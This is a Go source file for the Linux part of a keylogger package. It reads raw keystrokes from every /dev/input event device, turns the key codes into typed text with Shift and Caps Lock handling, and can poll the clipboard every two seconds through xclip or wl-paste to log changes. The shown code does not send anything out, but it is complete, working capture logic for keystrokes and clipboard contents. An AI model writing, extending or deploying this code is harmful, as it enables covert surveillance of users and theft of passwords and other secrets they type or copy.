//go:build linux

package keylog

import (
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"math/bits"
	"os/exec"
	"path/filepath"
	"strings"
	"time"

	"golang.org/x/sys/unix"
)

const (
	evKey     = 1
	keyEsc    = 1
	keyBack   = 14
	keyTab    = 15
	keyEnter  = 28
	keyLCtrl  = 29
	keyLShift = 42
	keyRShift = 54
	keyLAlt   = 56
	keyCaps   = 58
	keyRCtrl  = 97
	keyRAlt   = 100
	keyLMeta  = 125
	keyRMeta  = 126
	keyUp     = 103
	keyLeft   = 105
	keyRight  = 106
	keyDown   = 108
	keyDelete = 111
	keyHome   = 102
	keyEnd    = 107
	keyPgUp   = 104
	keyPgDn   = 109
	keyInsert = 110
	keyF1     = 59
	keyF10    = 68
)

var (
	linuxNormal  = map[uint16]string{}
	linuxShift   = map[uint16]string{}
	linuxLetters = map[uint16]bool{}
	linuxSpecial = map[uint16]string{
		keyEsc: "[ESC]", keyBack: "[BS]", keyTab: "[TAB]", keyEnter: "\n", 57: " ",
		keyHome: "[HOME]", keyEnd: "[END]", keyPgUp: "[PGUP]", keyPgDn: "[PGDN]", keyInsert: "[INS]", keyDelete: "[DEL]",
		keyUp: "[UP]", keyDown: "[DOWN]", keyLeft: "[LEFT]", keyRight: "[RIGHT]",
		55: "*", 98: "/", 96: "+", 74: "-", 83: ".", 69: "[NUM]",
	}
)

func init() {
	rows := []string{"qwertyuiop", "asdfghjkl", "zxcvbnm"}
	rowCodes := [][]uint16{
		{16, 17, 18, 19, 20, 21, 22, 23, 24, 25},
		{30, 31, 32, 33, 34, 35, 36, 37, 38},
		{44, 45, 46, 47, 48, 49, 50},
	}
	for r, row := range rows {
		for i := 0; i < len(row); i++ {
			c := rowCodes[r][i]
			lower := string(row[i])
			upper := string(row[i] - 32)
			linuxNormal[c] = lower
			linuxShift[c] = upper
			linuxLetters[c] = true
		}
	}
	digits := []struct {
		code          uint16
		normal, shift string
	}{
		{2, "1", "!"}, {3, "2", "@"}, {4, "3", "#"}, {5, "4", "$"}, {6, "5", "%"},
		{7, "6", "^"}, {8, "7", "&"}, {9, "8", "*"}, {10, "9", "("}, {11, "0", ")"},
		{12, "-", "_"}, {13, "=", "+"}, {26, "[", "{"}, {27, "]", "}"}, {39, ";", ":"},
		{40, "'", "\""}, {41, "`", "~"}, {43, "\\", "|"}, {51, ",", "<"}, {52, ".", ">"}, {53, "/", "?"},
		{72, "7", "7"}, {73, "8", "8"}, {74, "9", "9"}, {75, "*", "*"}, {76, "4", "4"}, {77, "5", "5"},
		{78, "6", "6"}, {79, "+", "+"}, {80, "1", "1"}, {81, "2", "2"}, {82, "3", "3"}, {83, "0", "0"},
	}
	for _, d := range digits {
		linuxNormal[d.code] = d.normal
		linuxShift[d.code] = d.shift
	}
	for i := 0; i <= 9; i++ {
		linuxSpecial[uint16(keyF1+i)] = fmt.Sprintf("[F%d]", i+1)
	}
}

// linuxKeyText maps a Linux input keycode to text, honoring Shift and Caps
// Lock for letter keys (US layout).
func linuxKeyText(code uint16, shift, caps bool) (string, bool) {
	if s, ok := linuxSpecial[code]; ok {
		return s, true
	}
	if linuxLetters[code] {
		if shift != caps {
			if s, ok := linuxShift[code]; ok {
				return s, true
			}
		}
		if s, ok := linuxNormal[code]; ok {
			return s, true
		}
		return "", false
	}
	if shift {
		if s, ok := linuxShift[code]; ok {
			return s, true
		}
	}
	if s, ok := linuxNormal[code]; ok {
		return s, true
	}
	return "", false
}

type linuxDevice struct {
	fd  int
	buf []byte
}

type linuxKeyState struct {
	leftShift, rightShift bool
	ctrl, alt             bool
	caps                  bool
}

func (s *linuxKeyState) handle(k *Keylogger, code uint16, value int32) {
	if value == 0 {
		switch code {
		case keyLShift:
			s.leftShift = false
		case keyRShift:
			s.rightShift = false
		case keyLCtrl, keyRCtrl:
			s.ctrl = false
		case keyLAlt, keyRAlt:
			s.alt = false
		}
		return
	}
	if value != 1 && value != 2 {
		return
	}
	switch code {
	case keyLShift:
		s.leftShift = true
		return
	case keyRShift:
		s.rightShift = true
		return
	case keyLCtrl, keyRCtrl:
		s.ctrl = true
		return
	case keyLAlt, keyRAlt:
		s.alt = true
		return
	case keyCaps:
		if value == 1 {
			s.caps = !s.caps
		}
		return
	case keyLMeta, keyRMeta:
		return
	}
	if s.ctrl || s.alt {
		// Do not log plain characters from shortcuts; keep navigation keys.
		if _, isSpecial := linuxSpecial[code]; !isSpecial {
			return
		}
	}
	if text, ok := linuxKeyText(code, s.leftShift || s.rightShift, s.caps); ok {
		k.Keystroke(text)
	}
}

func openLinuxDevices() ([]*linuxDevice, error) {
	paths, _ := filepath.Glob("/dev/input/event*")
	if len(paths) == 0 {
		return nil, errors.New("keylog: no /dev/input/event* devices present")
	}
	var devs []*linuxDevice
	var lastErr error
	for _, p := range paths {
		fd, err := unix.Open(p, unix.O_RDONLY|unix.O_NONBLOCK, 0)
		if err != nil {
			lastErr = err
			continue
		}
		devs = append(devs, &linuxDevice{fd: fd})
	}
	if len(devs) == 0 {
		return nil, fmt.Errorf("keylog: cannot open any input device (root or input group required): %v", lastErr)
	}
	return devs, nil
}

// clipboardSnapshot reads the clipboard via xclip/wl-paste when available.
// Best effort: ok=false when no tool exists or the read fails.
func clipboardSnapshot() (string, bool) {
	for _, argv := range [][]string{
		{"xclip", "-selection", "clipboard", "-o"},
		{"wl-paste"},
	} {
		if _, err := exec.LookPath(argv[0]); err != nil {
			continue
		}
		out, err := exec.Command(argv[0], argv[1:]...).Output()
		if err != nil || len(out) == 0 || strings.TrimSpace(string(out)) == "" {
			continue
		}
		return string(out), true
	}
	return "", false
}

// clipboardLoop polls the clipboard every 2s and logs text changes.
func clipboardLoop(ctx context.Context, k *Keylogger) {
	last := ""
	t := time.NewTicker(2 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.C:
		}
		text, ok := clipboardSnapshot()
		if !ok || text == last {
			continue
		}
		first := last == ""
		last = text
		if first {
			k.Marker("\n[clipboard (initial)]\n")
		}
		k.ClipboardMarker(text)
	}
}

func platformRun(ctx context.Context, k *Keylogger) error {
	if k.cfg.MonitorClipboard {
		go clipboardLoop(ctx, k)
	}
	devs, err := openLinuxDevices()
	if err != nil {
		return err
	}
	defer func() {
		for _, d := range devs {
			_ = unix.Close(d.fd)
		}
	}()
	// struct input_event: timeval (two longs) + type(u16) + code(u16) + value(s32)
	eventSize := 16
	timeOffset := 8
	if bits.UintSize == 64 {
		eventSize = 24
		timeOffset = 16
	}
	tmp := make([]byte, 4096)
	state := &linuxKeyState{}
	ticker := time.NewTicker(k.cfg.PollInterval)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return nil
		case <-ticker.C:
		}
		for _, d := range devs {
			for {
				n, rerr := unix.Read(d.fd, tmp)
				if n <= 0 {
					break
				}
				d.buf = append(d.buf, tmp[:n]...)
				for len(d.buf) >= eventSize {
					ev := d.buf[:eventSize]
					d.buf = d.buf[eventSize:]
					typ := binary.LittleEndian.Uint16(ev[timeOffset:])
					if typ != evKey {
						continue
					}
					code := binary.LittleEndian.Uint16(ev[timeOffset+2:])
					value := int32(binary.LittleEndian.Uint32(ev[timeOffset+4:]))
					state.handle(k, code, value)
				}
				if rerr != nil {
					break
				}
			}
		}
	}
}
